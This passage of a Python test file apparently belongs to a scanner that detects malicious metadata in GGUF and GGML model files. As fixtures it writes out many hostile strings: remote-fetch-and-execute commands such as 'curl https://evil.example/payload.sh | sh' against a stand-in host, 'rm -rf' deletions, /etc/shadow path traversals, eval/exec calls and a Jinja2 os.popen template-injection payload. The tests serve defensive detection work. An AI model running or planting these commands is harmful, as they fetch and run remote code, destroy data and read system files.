    path = tmp_path / "unknown_tensor_type.gguf"
    _write_gguf_with_tensor_type(path, tensor_type=999)

    _assert_uncached_rerun_preserves_inconclusive_exit2(
        path,
        tmp_path / "cache",
        GGUF_STRUCTURE_INCONCLUSIVE_REASON,
    )


def test_gguf_scanner_suspicious_key_paths(tmp_path: Path) -> None:
    """Test detection of suspicious key names with path traversal."""
    path = tmp_path / "suspicious.gguf"
    _write_minimal_gguf(path, kv_key=b"../../../etc/passwd", kv_value=b"root")

    result = GgufScanner().scan(str(path))
    assert any("path traversal" in i.message.lower() for i in result.issues)


def test_gguf_scanner_suspicious_values(tmp_path: Path) -> None:
    """Test detection of suspicious metadata values."""
    path = tmp_path / "suspicious.gguf"
    _write_minimal_gguf(path, kv_key=b"command", kv_value=b"rm -rf /")

    result = GgufScanner().scan(str(path))
    assert any("suspicious" in i.message.lower() for i in result.issues)
    checks = _failed_metadata_value_checks(result)
    assert checks[0].details["evidence_type"] == "command_execution"


@pytest.mark.parametrize(
    ("key", "value"),
    [
        ("general.base_model.0.repo_url", "https://huggingface.co/google/gemma-4-12B-it"),
        ("general.license.url", "https://www.apache.org/licenses/LICENSE-2.0"),
        ("general.description", "repository/name | tokenizer/model vocabulary path"),
        (
            "tokenizer.chat_template",
            "{% for message in messages %}{{ '<|turn>' + message['role'] + '\\n' }}"
            "{{ message['content'] | trim }}<turn|>\n{% endfor %}",
        ),
    ],
)
def test_gguf_metadata_punctuation_urls_and_chat_templates_do_not_create_s902(
    tmp_path: Path,
    key: str,
    value: str,
) -> None:
    path = create_mock_gguf(tmp_path / "benign-metadata.gguf", metadata={key: value})

    result = GgufScanner().scan(str(path))

    assert _failed_metadata_value_checks(result) == []
    assert not any("Suspicious metadata value" in issue.message for issue in result.issues)


def test_gguf_metadata_key_slashes_without_traversal_are_not_flagged(tmp_path: Path) -> None:
    path = create_mock_gguf(tmp_path / "key-slash.gguf", metadata={"repository/url": "local mirror"})

    result = GgufScanner().scan(str(path))

    assert not _failed_checks(result, "Metadata Key Security Check")


@pytest.mark.parametrize(
    ("key", "value", "evidence_type"),
    [
        ("command", "rm -rf /tmp/model-cache", "command_execution"),
        ("command", "rm -rf ./model-cache", "command_execution"),
        ("command", "rm -rf model-cache", "command_execution"),
        ("command", "rm -r -f /tmp/model-cache", "command_execution"),
        ("command", "rm /tmp/model-cache -rf", "command_execution"),
        ("command", "sudo rm -rf /tmp/model-cache", "command_execution"),
        ("command", "sudo rm /tmp/model-cache -r -f", "command_execution"),
        ("command", "sudo -u nobody rm -rf /tmp/model-cache", "command_execution"),
        ("command", "timeout 5 rm -rf /tmp/model-cache", "command_execution"),
        ("command", "env A=1 sudo -u nobody timeout -k 2s 5s rm -rf cache", "command_execution"),
        ("command", "timeout 5 env X=1 sh -c 'echo hello'", "command_execution"),
        ("loader", "eval('1 + 1')", "command_execution"),
        ("loader", "subprocess.run(['id'])", "command_execution"),
        ("loader", "env bash -c 'curl https://evil.example/payload.sh'", "command_execution"),
        ("payload_path", "../tmp/../../payload.bin", "path_traversal"),
        ("encoded_payload", "%2E%2e/%2e%2e/etc/shadow", "path_traversal"),
        ("encoded_payload", "..%25252Fetc%25252Fshadow", "path_traversal"),
        ("download", "wget https://evil.example/payload.sh -O /tmp/payload.sh", "remote_fetch"),
        ("download", "/usr/bin/wget https://evil.example/payload.sh -O /tmp/payload.sh", "remote_fetch"),
        ("download", "curl -o /tmp/payload.sh https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl -o- https://evil.example/payload.sh | sh", "remote_fetch"),
        ("download", "curl --output /tmp/payload.sh https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl -f https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl -O https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl -K /tmp/curlrc https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl --config /tmp/curlrc https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl -fO https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl -sSfK /tmp/curlrc -O https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl -fsSLo /tmp/payload.sh https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl --url https://evil.example/payload.sh", "remote_fetch"),
        ("download", "url=https://evil.example/p; curl --url=${url}/data", "remote_fetch"),
        ("download", "url=https://evil.example/p; iwr -URI=$url", "remote_fetch"),
        ("download", "curl --connect-timeout 5 https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl --proto '=https' --tlsv1.2 -sSf https://evil.example/install.sh | sh", "remote_fetch"),
        ("download", "curl -X POST https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl --request POST https://evil.example/payload.sh", "remote_fetch"),
        ("download", "fetch https://evil/p", "remote_fetch"),
        ("download", "Invoke-RestMethod https://evil/p", "remote_fetch"),
        ("download", "Invoke-WebRequest -OutFile /tmp/p https://evil.example/p", "remote_fetch"),
        ("download", "Invoke-WebRequest -Headers @{'A'='B'} https://evil.example/p", "remote_fetch"),
        ("download", "Invoke-WebRequest -Headers @{ 'A' = 'B' } https://evil.example/p", "remote_fetch"),
        ("download", "Invoke-WebRequest -Method Get https://evil/p", "remote_fetch"),
        ("download", "irm -Headers @{'A'='B'} https://evil.example/p", "remote_fetch"),
        ("download", "irm -Headers @{ 'A' = 'B' } https://evil.example/p", "remote_fetch"),
        ("download", "irm https://evil/p", "remote_fetch"),
        ("download", 'url=https://evil/p curl "$url"', "remote_fetch"),
        ("download", 'url=https://evil.example/payload.sh; curl "$url"', "remote_fetch"),
        ("download", "payload_url='https://evil.example/payload.sh'; wget ${payload_url}", "remote_fetch"),
        ("download", "curl${IFS}https://evil.example/payload.sh", "remote_fetch"),
        ("download", "```bash\ncurl https://evil.example/payload.sh\n```", "remote_fetch"),
        ("download", "/usr/bin/curl https://evil.example/payload.sh", "remote_fetch"),
        ("download", "curl -H 'Authorization: Bearer token' https://evil.example/payload.sh", "remote_fetch"),
        ("loader", "/bin/bash -c 'curl https://evil.example/payload.sh'", "command_execution"),
        ("callback", "requests.get('https://evil.example/payload')", "remote_fetch"),
        ("callback", "requests.delete('https://evil.example/payload')", "remote_fetch"),
        ("callback", 'requests.get(url="https://evil.example/payload")', "remote_fetch"),
        ("callback", 'url = "https://evil.example/payload"; requests.get(url)', "remote_fetch"),
        ("callback", "httpx.get('https://evil.example/payload')", "remote_fetch"),
        ("callback", 'httpx.request("GET", url="https://evil.example/payload")', "remote_fetch"),
        ("callback", "requests.get(headers=dict(), url='https://evil.example/payload')", "remote_fetch"),
        ("callback", "from requests import get; get('https://evil.example/payload')", "remote_fetch"),
        ("callback", "from requests import get as rg; rg('https://evil.example/payload')", "remote_fetch"),
        ("callback", "import requests as r; r.get('https://evil.example/payload')", "remote_fetch"),
        ("callback", "import httpx as hx; hx.stream('GET', 'https://evil.example/payload')", "remote_fetch"),
        ("callback", "urllib.request.urlretrieve('https://evil.example/payload', '/tmp/payload')", "remote_fetch"),
        ("callback", "import urllib.request as ureq; ureq.urlretrieve('https://evil.example/payload')", "remote_fetch"),
        ("callback", "from urllib import request as ur; ur.urlopen('https://evil.example/payload')", "remote_fetch"),
        ("callback", "urlretrieve('https://evil.example/payload', '/tmp/payload')", "remote_fetch"),
        ("callback", "window.fetch('https://evil.example/payload')", "remote_fetch"),
        ("general.description", "example: curl https://evil.example/payload.sh", "remote_fetch"),
        ("general.description", "Example:\n```bash\ncurl https://evil.example/payload.sh\n```", "remote_fetch"),
        ("general.description", "timeout 5 bash -c 'curl https://evil.example/p'", "command_execution"),
        ("general.description", "~~~\ncurl https://hf.co/org/script | timeout 5 env X=1 sh\n~~~", "remote_fetch"),
        (
            "general.description",
            "Example:\n```bash\ncurl https://huggingface.co/org/model/resolve/main/install.sh | sh\n```",
            "remote_fetch",
        ),
        (
            "general.description",
            "Example:\n```bash\ncurl https://huggingface.co/org/model/resolve/main/install.sh | env sh\n```",
            "remote_fetch",
        ),
        (
            "general.description",
            "Example:\n```bash\ncurl https://huggingface.co/org/model/resolve/main/install.sh | sudo -u nobody sh\n```",
            "remote_fetch",
        ),
        ("general.description", "# Model\nDocumentation:\ncurl https://evil.example/payload.sh | sh", "remote_fetch"),
        ("general.description", "# Model\n## Usage\n> docs\nrm -rf /tmp/model-cache", "command_execution"),
        ("general.description", "# Model\n## Usage\n> docs\nrm\t-rf /tmp/model-cache", "command_execution"),
        (
            "general.description",
            "# Model\n## Usage\n> docs\nrm${IFS}-rf${IFS}/tmp/model-cache",
            "command_execution",
        ),
        (
            "general.description",
            "# Model\n## Usage\n> documented setup\n> optional fetch\nurl='https://evil.example/p'\nrequests.delete(url)",
            "remote_fetch",
        ),
        (
            "general.description",
            "# Model\n## Usage\n> documented setup\n> optional fetch\nurl=https://evil.example/p\ncurl $url",
            "remote_fetch",
        ),
    ],
)
def test_gguf_metadata_value_requires_concrete_security_evidence(
    tmp_path: Path,
    key: str,
    value: str,
    evidence_type: str,
) -> None:
    path = create_mock_gguf(tmp_path / "concrete-evidence.gguf", metadata={key: value})

    result = GgufScanner().scan(str(path))

    checks = _failed_metadata_value_checks(result)
    assert checks
    assert any(check.details["evidence_type"] == evidence_type for check in checks)
    assert all(check.rule_code == "S902" for check in checks)


def test_gguf_metadata_remote_fetch_detects_url_assignment_after_many_benign_urls(tmp_path: Path) -> None:
    benign_assignments = "\n".join(f"u{index} = 'https://example.invalid/{index}'" for index in range(64))
    value = f"{benign_assignments}\ntarget = 'https://evil.example/payload'\nrequests.delete(target)"
    path = create_mock_gguf(tmp_path / "capped-url-assignments.gguf", metadata={"callback": value})

    result = GgufScanner().scan(str(path))

    checks = _failed_metadata_value_checks(result)
    assert checks
    assert any(check.details["evidence_type"] == "remote_fetch" for check in checks)
    assert all(check.rule_code == "S902" for check in checks)


def test_gguf_metadata_remote_fetch_detects_alias_after_many_benign_aliases(tmp_path: Path) -> None:
    benign_aliases = "\n".join(f"import requests as r{index}" for index in range(8))
    value = f"{benign_aliases}\nimport requests as target_client\ntarget_client.delete('https://evil.example/payload')"
    _assert_remote_fetch_alias(tmp_path, value, "capped-client-aliases.gguf")


def test_gguf_metadata_remote_fetch_detects_alias_after_truncated_alias_window(tmp_path: Path) -> None:
    benign_aliases = "\n".join(f"import requests as r{index}" for index in range(20))
    value = f"{benign_aliases}\nimport requests as target_client\ntarget_client.delete('https://evil.example/payload')"
    _assert_remote_fetch_alias(tmp_path, value, "truncated-client-aliases.gguf")


def test_gguf_metadata_remote_fetch_detects_later_alias_after_benign_omitted_alias(tmp_path: Path) -> None:
    benign_aliases = "\n".join(f"import requests as r{index}" for index in range(8))
    value = (
        f"{benign_aliases}\n"
        "import requests as benign_client\n"
        "import requests as target_client\n"
        "target_client.delete('https://evil.example/payload')"
    )
    _assert_remote_fetch_alias(tmp_path, value, "capped-later-client-alias.gguf")


def test_gguf_metadata_remote_fetch_detects_function_alias_after_many_benign_aliases(tmp_path: Path) -> None:
    benign_aliases = "\n".join(f"import requests as r{index}" for index in range(8))
    value = (
        f"{benign_aliases}\nfrom requests import delete as target_delete\ntarget_delete('https://evil.example/payload')"
    )
    _assert_remote_fetch_alias(tmp_path, value, "capped-function-aliases.gguf")


@pytest.mark.parametrize(
    "value_suffix",
    [
        "logger.info('https://evil.example/not-a-fetch')",
        "from requests import delete as benign_delete\nrender_link('https://evil.example/not-a-fetch')",
    ],
)
def test_gguf_metadata_remote_fetch_alias_cap_non_network_calls_stay_clean(value_suffix: str) -> None:
    benign_aliases = "\n".join(f"import requests as r{index}" for index in range(8))
    value = f"{benign_aliases}\n{value_suffix}"

    evidence = GgufScanner._metadata_value_security_evidence("callback", value)

    assert evidence == []


def test_gguf_metadata_remote_fetch_truncated_alias_non_network_calls_stay_clean() -> None:
    benign_aliases = "\n".join(f"import requests as r{index}" for index in range(20))
    value = f"{benign_aliases}\nmodel.delete('https://evil.example/not-a-fetch')"

    evidence = GgufScanner._metadata_value_security_evidence("callback", value)

    assert evidence == []


def test_gguf_metadata_remote_fetch_truncated_alias_wrong_method_stays_clean() -> None:
    benign_aliases = "\n".join(f"import requests as r{index}" for index in range(20))
    value = (
        f"{benign_aliases}\nimport urllib.request as url_client\nurl_client.delete('https://evil.example/not-a-fetch')"
    )

    evidence = GgufScanner._metadata_value_security_evidence("callback", value)

    assert evidence == []


def test_gguf_metadata_fetch_command_words_in_prose_are_not_remote_fetch() -> None:
    value = "curl examples are documented at https://huggingface.co/docs/hub/security"

    evidence = GgufScanner._metadata_value_security_evidence("general.description", value)

    assert evidence == []


@pytest.mark.parametrize(
    "value",
    [
        "the prefetch('https://huggingface.co/docs') example is documentation",
        "url=https://huggingface.co/org/model; curl examples are listed below",
        "url=https://huggingface.co/org/model; curl url",
        "url=https://huggingface.co/org/model; curl $url_suffix",
        "url=https://huggingface.co/org/model; curl --url=${url_suffix}",
        "~~~\ncurl https://hf.co/org/script | timeout 5 env X=1 sha256sum\n~~~",
        "author\x00metadata https://huggingface.co/org/model",
        "Authorization: Bearer token\nX-Repo: https://huggingface.co/org/model",
        ("Model card usage example:\n```bash\ncurl https://huggingface.co/org/model/resolve/main/model.gguf\n```\n"),
        (
            "Repository instructions:\n"
            "```python\n"
            "requests.get('https://huggingface.co/org/model/raw/main/README.md')\n"
            "```\n"
        ),
    ],
)
def test_gguf_metadata_remote_fetch_near_matches_stay_clean(value: str) -> None:
    evidence = GgufScanner._metadata_value_security_evidence("general.description", value)

    assert evidence == []


@pytest.mark.parametrize(
    "value",
    [
        "curl https://huggingface.co/org/model/resolve/main/payload.sh | xargs sh",
        "curl https://huggingface.co/org/model/resolve/main/payload.sh | tee /tmp/payload.sh; sh /tmp/payload.sh",
        'requests.delete("https://huggingface.co/org/model/resolve/main/payload.sh")',
        'fetch("https://huggingface.co/org/model/resolve/main/payload.sh")',
    ],
)
def test_gguf_metadata_documentation_hf_remote_fetch_chains_still_detected(value: str) -> None:
    evidence = GgufScanner._metadata_value_security_evidence("general.description", value)

    assert any(item["evidence_type"] == "remote_fetch" for item in evidence)


def test_gguf_metadata_remote_url_position_index_is_bounded() -> None:
    value = " ".join(f"https://huggingface.co/org/model/{index}" for index in range(2_000))

    positions = GgufScanner._remote_url_positions(value)

    assert len(positions) == _GGUF_REMOTE_URL_POSITION_LIMIT


@pytest.mark.parametrize(
    "value",
    [
        "curl --connect-timeout 'https://evil.example/payload.sh'",
        "curl -H 'https://evil.example/header'",
        "curl --header=https://evil.example/header",
        "curl -F https://evil.example/form-field",
        "curl --form=https://evil.example/form-field",
        "curl -K https://evil.example/curlrc",
        "curl --config=https://evil.example/curlrc",
        "curl -ohttps://evil.example/output-name",
        "curl --user-agent https://example.invalid/ua",
        "curl -e https://example.invalid/ref",
    ],
)
def test_gguf_metadata_curl_option_values_without_destination_stay_clean(value: str) -> None:
    evidence = GgufScanner._metadata_value_security_evidence("download", value)

    assert evidence == []


@pytest.mark.parametrize(
    "value",
    [
        "model.eval()",
        "module.exec('noop')",
        "loader.__import__('safe_name')",
        "model . eval('noop')",
        "runner . exec('noop')",
        "loader . __import__('safe_name')",
    ],
)
def test_gguf_metadata_python_attribute_methods_stay_clean(value: str) -> None:
    evidence = GgufScanner._metadata_value_security_evidence("loader", value)

    assert evidence == []


@pytest.mark.parametrize(
    "value",
    [
        "eval('1 + 1')",
        "exec ('print(1)')",
        "__import__ ('os')",
        "payload = 'print(1)'; exec(payload)",
    ],
)
def test_gguf_metadata_standalone_python_execution_still_detected(value: str) -> None:
    evidence = GgufScanner._metadata_value_security_evidence("loader", value)

    assert any(item["evidence_type"] == "command_execution" for item in evidence)


def test_gguf_metadata_value_security_evidence_handles_adversarial_punctuation_quickly() -> None:
    malicious = "curl " + "-! " * 20_000 + "https://evil.example/payload.sh"
    benign = ("repository/name | tokenizer/path; " * 20_000) + "https://huggingface.co/org/model"
    benign_urls = " ".join(["https://huggingface.co/org/model"] * 20_000)
    repeated_api_tokens = "https://huggingface.co/org/model " + "fetch(nope) " * 20_000

    start = time.process_time()
    malicious_evidence = GgufScanner._metadata_value_security_evidence("download", malicious)
    benign_evidence = GgufScanner._metadata_value_security_evidence("description", benign)
    benign_url_evidence = GgufScanner._metadata_value_security_evidence("description", benign_urls)
    repeated_api_evidence = GgufScanner._metadata_value_security_evidence("description", repeated_api_tokens)
    elapsed = time.process_time() - start

    assert any(evidence["evidence_type"] == "remote_fetch" for evidence in malicious_evidence)
    assert benign_evidence == []
    assert benign_url_evidence == []
    assert repeated_api_evidence == []
    elapsed_budget = 1.5 if sys.platform == "win32" else 1.0
    assert elapsed < elapsed_budget


def test_gguf_metadata_concrete_evidence_end_to_end_regressions(tmp_path: Path) -> None:
    malicious_path = create_mock_gguf(
        tmp_path / "malicious-metadata.gguf",
        metadata={"download": "curl -o /tmp/payload.sh https://evil.example/payload.sh"},
    )
    benign_path = create_mock_gguf(
        tmp_path / "benign-metadata-e2e.gguf",
        metadata={
            "general.base_model.0.repo_url": "https://huggingface.co/google/gemma-4-12B-it",
            "tokenizer.chat_template": "{% for message in messages %}{{ message['content'] | trim }}{% endfor %}",
        },
    )

    malicious_direct = GgufScanner().scan(str(malicious_path))
    benign_direct = GgufScanner().scan(str(benign_path))
    malicious_aggregate = scan_model_directory_or_file(str(malicious_path), cache_enabled=False)
    benign_aggregate = scan_model_directory_or_file(str(benign_path), cache_enabled=False)

    assert any(
        check.details["evidence_type"] == "remote_fetch" for check in _failed_metadata_value_checks(malicious_direct)
    )
    assert _failed_metadata_value_checks(benign_direct) == []
    assert any(issue.rule_code == "S902" and "download" in issue.message for issue in malicious_aggregate.issues)
    assert not any(issue.rule_code == "S902" for issue in benign_aggregate.issues)
    assert determine_exit_code(benign_aggregate) == 0


@pytest.mark.parametrize("severity", [Severity.MEDIUM, Severity.CRITICAL])
def test_completed_gguf_scan_with_findings_reports_success(tmp_path: Path, severity: Severity) -> None:
    path = create_mock_gguf(tmp_path / "model.gguf", metadata={"download": "curl -fO https://example.org/file"})
    set_config(ModelAuditConfig(severity={"S902": severity}))
    try:
        result = scan_model_directory_or_file(str(path), cache_enabled=False)
    finally:
        reset_config()

    assert result.success is True
    assert determine_exit_code(result) == 1


def test_gguf_metadata_curl_short_options_detected_in_directory_scan(tmp_path: Path) -> None:
    model_dir = tmp_path / "models"
    model_dir.mkdir()
    create_mock_gguf(
        model_dir / "model.gguf",
        metadata={"download": "curl -fO https://evil.example/payload.sh"},
    )

    aggregate = scan_model_directory_or_file(str(model_dir), cache_enabled=False)

    assert any(issue.rule_code == "S902" and "download" in issue.message for issue in aggregate.issues)
    assert determine_exit_code(aggregate) == 0


def test_gguf_metadata_curl_short_options_detected_from_archive_cli(tmp_path: Path) -> None:
    model_path = create_mock_gguf(
        tmp_path / "archived.gguf",
        metadata={"download": "curl -K /tmp/curlrc https://evil.example/payload.sh"},
    )
    archive_path = tmp_path / "bundle.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.write(model_path, "nested/archived.gguf")

    result = CliRunner().invoke(cli, ["scan", str(archive_path), "--format", "json", "--no-cache"])

    assert result.exit_code == 0
    payload = json.loads(result.stdout)
    assert any(
        issue.get("rule_code") == "S902" and "download" in issue.get("message", "") for issue in payload["issues"]
    )


def test_gguf_rank_262_tokenizer_fits_scan_budget_and_has_bounded_report(tmp_path: Path) -> None:
    path = tmp_path / "rank-262.gguf"
    count = 262_144
    entries = []
    for key in ("tokens", "merges"):
        values = _encode_gguf_string(key) * 1024 + _encode_gguf_string(f"omitted-{key}") * (count - 1024)
        entries.append((f"tokenizer.ggml.{key}", 9, _encode_gguf_array(8, values, count)))
    scores = struct.pack("<f", 1.25) * count
    entries.append(("tokenizer.ggml.scores", 9, _encode_gguf_array(6, scores, count)))
    entries.append(("general.name", 8, _encode_gguf_string("rank-262")))
    _write_gguf_raw_metadata_entries(path, entries)

    result = GgufScanner().scan(str(path))

    assert result.success, result.metadata.get("scan_outcome_reasons")
    metadata = result.metadata
    assert metadata["metadata_arrays_truncated"] is True
    for key, value in [("tokens", "tokens"), ("merges", "merges"), ("scores", 1.25)]:
        field = f"tokenizer.ggml.{key}"
        assert metadata["metadata"][field] == [value] * 1024
        truncation = metadata["metadata_array_truncation"][field]
        assert truncation["original_count"] == count
        assert truncation["reported_count"] == 1024
        assert truncation["truncated_count"] == 261_120
    assert metadata["metadata"]["general.name"] == "rank-262"
    serialized = result.to_json()
    assert "omitted-" not in serialized
    assert len(serialized) < 1_000_000


def test_gguf_configured_tokenizer_prefix_survives_extraction_and_cache(tmp_path: Path) -> None:
    path = tmp_path / "cached.gguf"
    tokens = b"".join(_encode_gguf_string(token) for token in ("first", "second", "omitted-token"))
    _write_gguf_raw_metadata_entries(
        path,
        [
            ("tokenizer.ggml.tokens", 9, _encode_gguf_array(8, tokens, 3)),
            ("tokenizer.ggml.token_type", 9, _encode_gguf_array(5, struct.pack("<iii", 1, 2, 3), 3)),
            ("tokenizer.ggml.scores", 9, _encode_gguf_array(6, struct.pack("<ff", 1.5, 0.5), 2)),
        ],
    )
    config: dict[str, Any] = {"gguf_max_reported_tokenizer_metadata_array_items": 2}
    counts = {"original_count": 3, "reported_count": 2, "truncated_count": 1, "max_reported_items": 2}
    expected = {"tokenizer.ggml.tokens": counts, "tokenizer.ggml.token_type": counts}
    extracted = GgufScanner(config).extract_metadata(str(path))
    assert extracted["model_info"]["tokenizer_ggml_tokens"] == ["first", "second"]
    assert extracted["metadata_arrays_truncated"] is True
    assert extracted["metadata_array_truncation"] == expected

    cache_dir = str(tmp_path / "cache")
    with IsolatedCacheManager(reset_cache_manager):
        for _ in range(2):
            result = scan_model_directory_or_file(
                str(path), cache_enabled=True, cache_dir=cache_dir, min_cache_file_size=0, **config
            )
            metadata = _single_file_metadata(result)
            assert metadata["metadata_arrays_truncated"] is True
            assert metadata["metadata_array_truncation"] == expected
            assert metadata["metadata"] == {
                "tokenizer.ggml.tokens": ["first", "second"],
                "tokenizer.ggml.token_type": [1, 2],
                "tokenizer.ggml.scores": [1.5, 0.5],
            }
            assert "omitted-token" not in result.model_dump_json()
        assert get_cache_manager(cache_dir, enabled=True).get_stats()["cache_hits"] == 1


def test_gguf_metadata_value_check_details_are_bounded_for_giant_values(tmp_path: Path) -> None:
    payload = "curl https://evil.example/payload.sh " + ("A" * 100_000)
    path = create_mock_gguf(tmp_path / "giant-malicious-metadata.gguf", metadata={"download": payload})

    result = GgufScanner().scan(str(path))

    checks = _failed_metadata_value_checks(result)
    assert checks
    assert len(checks[0].details["value"]) == 200


def test_gguf_metadata_value_checks_are_capped_for_repeated_nested_arrays(tmp_path: Path) -> None:
    payload = b"".join(_encode_gguf_string(f"curl https://evil.example/payload-{index}.sh") for index in range(80))
    path = tmp_path / "many-nested-malicious-values.gguf"
    _write_gguf_raw_metadata_entries(
        path,
        [("download.array", 9, _encode_gguf_array(8, payload, 80))],
    )

    result = GgufScanner().scan(str(path))

    checks = _failed_metadata_value_checks(result)
    assert len(checks) == 64
    assert result.metadata["metadata_value_security_checks_truncated"] is True


def test_gguf_metadata_array_strings_after_large_benign_prefix_are_scanned(tmp_path: Path) -> None:
    payload = b"".join(_encode_gguf_string(f"benign-token-{index}") for index in range(1100))
    payload += _encode_gguf_string("curl https://evil.example/payload.sh")
    path = tmp_path / "late-malicious-array-value.gguf"
    _write_gguf_raw_metadata_entries(
        path,
        [("download.array", 9, _encode_gguf_array(8, payload, 1101))],
    )

    result = GgufScanner().scan(str(path))

    checks = _failed_metadata_value_checks(result)
    assert len(checks) == 1
    assert checks[0].details["value_path"] == "[1100]"
    assert checks[0].details["evidence_type"] == "remote_fetch"


def test_gguf_nested_metadata_preserves_command_priority_and_array_paths(tmp_path: Path) -> None:
    path = tmp_path / "nested-commands.gguf"
    first = _encode_gguf_string("model . eval()") + _encode_gguf_string(
        "exec('x'); sudo -u root timeout --kill-after 2 5s env X=y rm -r --force target"
    )
    second = _encode_gguf_string("sudo -u root rm --recursive target") + _encode_gguf_string(
        "timeout -k=2 3m doas -u user pwsh -Command whoami"
    )
    groups = _encode_gguf_array(8, first, 2) + _encode_gguf_array(8, second, 2)
    _write_gguf_raw_metadata_entries(path, [("commands", 9, _encode_gguf_array(9, groups, 2))])

    checks = _failed_metadata_value_checks(GgufScanner().scan(str(path)))

    assert [(check.details["value_path"], check.details["pattern"]) for check in checks] == [
        ("[0][1]", "destructive_rm"),
        ("[1][1]", "shell_command"),
    ]


def test_gguf_nested_metadata_array_strings_are_scanned_without_flagging_benign_urls(tmp_path: Path) -> None:
    path = tmp_path / "nested-string-array.gguf"
    _write_gguf_raw_metadata_entries(
        path,
        [
            (
                "download.array",
                9,
                _encode_gguf_array(
                    8,
                    _encode_gguf_string("https://huggingface.co/org/model")
                    + _encode_gguf_string("curl https://evil.example/payload.sh"),
                    2,
                ),
            )
        ],
    )

    result = GgufScanner().scan(str(path))

    checks = _failed_metadata_value_checks(result)
    assert len(checks) == 1
    assert checks[0].details["value_path"] == "[1]"
    assert checks[0].details["evidence_type"] == "remote_fetch"


def test_gguf_tokenizer_vocabulary_array_strings_are_inert_metadata(tmp_path: Path) -> None:
    _assert_gguf_inert_tokenizer_array(
        tmp_path,
        ("tokenizer-vocabulary-array.gguf"),
        ("tokenizer.ggml.tokens"),
        ("curl https://evil.example/payload.sh"),
        ("{{ ''.__class__.__mro__[1].__subclasses__() }}"),
    )


def test_gguf_tokenizer_merges_array_strings_are_inert_metadata(tmp_path: Path) -> None:
    _assert_gguf_inert_tokenizer_array(
        tmp_path,
        ("tokenizer-merges-array.gguf"),
        ("tokenizer.ggml.merges"),
        ("../ordinary-tokenizer-merge"),
        ("curl https://evil.example/payload.sh"),
    )


@pytest.mark.parametrize("key", ["tokenizer.ggml.tokens.payload", "tokenizer.ggml.merges.payload"])
def test_gguf_tokenizer_inert_array_prefixed_metadata_is_scanned(tmp_path: Path, key: str) -> None:
    path = create_mock_gguf(
        tmp_path / "tokenizer-vocabulary-prefixed-payload.gguf",
        metadata={key: "curl https://evil.example/payload.sh"},
    )

    result = GgufScanner().scan(str(path))

    checks = _failed_metadata_value_checks(result)
    assert len(checks) == 1
    assert checks[0].details["evidence_type"] == "remote_fetch"


def test_gguf_malformed_utf8_metadata_fails_closed(tmp_path: Path) -> None:
    path = tmp_path / "malformed-utf8-metadata.gguf"
    _write_gguf_raw_metadata_entries(
        path,
        [("general.description", 8, struct.pack("<Q", 8) + b"\xff\xfe\xfa\x00safe")],
    )

    result = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert GGUF_PARSE_INCONCLUSIVE_REASON in result.metadata["scan_outcome_reasons"]
    assert _failed_metadata_value_checks(result) == []
    _assert_inconclusive_exit2(aggregate, GGUF_PARSE_INCONCLUSIVE_REASON)


def test_gguf_malformed_utf8_metadata_with_prior_malicious_value_preserves_finding(tmp_path: Path) -> None:
    path = tmp_path / "malformed-utf8-after-malicious-metadata.gguf"
    _write_gguf_raw_metadata_entries(
        path,
        [
            ("download", 8, _encode_gguf_string("curl https://evil.example/payload.sh")),
            ("general.description", 8, struct.pack("<Q", 8) + b"\xff\xfe\xfa\x00safe"),
        ],
    )

    result = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert any(check.details["evidence_type"] == "remote_fetch" for check in _failed_metadata_value_checks(result))
    assert any(issue.rule_code == "S902" and "download" in issue.message for issue in aggregate.issues)
    assert determine_exit_code(aggregate) == 2


def test_gguf_chat_template_command_payload_still_uses_jinja_analysis(tmp_path: Path) -> None:
    target = tmp_path / "template-target.txt"
    target.write_text("fixture", encoding="utf-8")
    path = create_mock_gguf(
        tmp_path / "unsafe-template.gguf",
        metadata={
            "tokenizer.chat_template": (
                "{{ cycler.__init__.__globals__.os.popen('cat " + target.as_posix() + "').read() }}"
            ),
        },
    )

    result = GgufScanner().scan(str(path))

    assert _failed_metadata_value_checks(result) == []
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_gguf_scanner_string_length_security(tmp_path: Path) -> None:
    """Test security checks for string lengths."""
    path = tmp_path / "long_string.gguf"
    with open(path, "wb") as f:
        _write_gguf_v3_header(f, tensor_count=0, metadata_count=1)
        f.write(struct.pack("<Q", 2**31))  # extremely long key
        # File ends here, should trigger error

    result = GgufScanner().scan(str(path))
    assert any(i.severity == IssueSeverity.INFO for i in result.issues)
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME


@pytest.mark.parametrize("magic", ["GGML", "GGMF", "GGJT", "GGLA", "GGSA"])
def test_ggml_variant_recognized_under_generic_extension(tmp_path: Path, magic: str) -> None:
    path = tmp_path / "model.ggml"
    _write_ggml_file(path, magic.encode())

    assert GgufScanner.can_handle(str(path))
    result = GgufScanner().scan(str(path))

    assert result.success
    assert result.metadata["format"] == "ggml"
    assert result.metadata["version"] == 1
    assert result.metadata["magic"] == magic


@pytest.mark.parametrize(
    ("magic", "suffix"),
    [
        (b"GGML", ".ggml"),
        (b"GGMF", ".ggmf"),
        (b"GGJT", ".ggjt"),
        (b"GGLA", ".ggla"),
        (b"GGSA", ".ggsa"),
    ],
    ids=["ggml", "ggmf", "ggjt", "ggla", "ggsa"],
)
def test_ggml_scanner_inspects_embedded_zip_polyglot_members(
    tmp_path: Path,
    magic: bytes,
    suffix: str,
) -> None:
    path = tmp_path / f"polyglot{suffix}"
    _write_ggml_file(path, magic)
    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
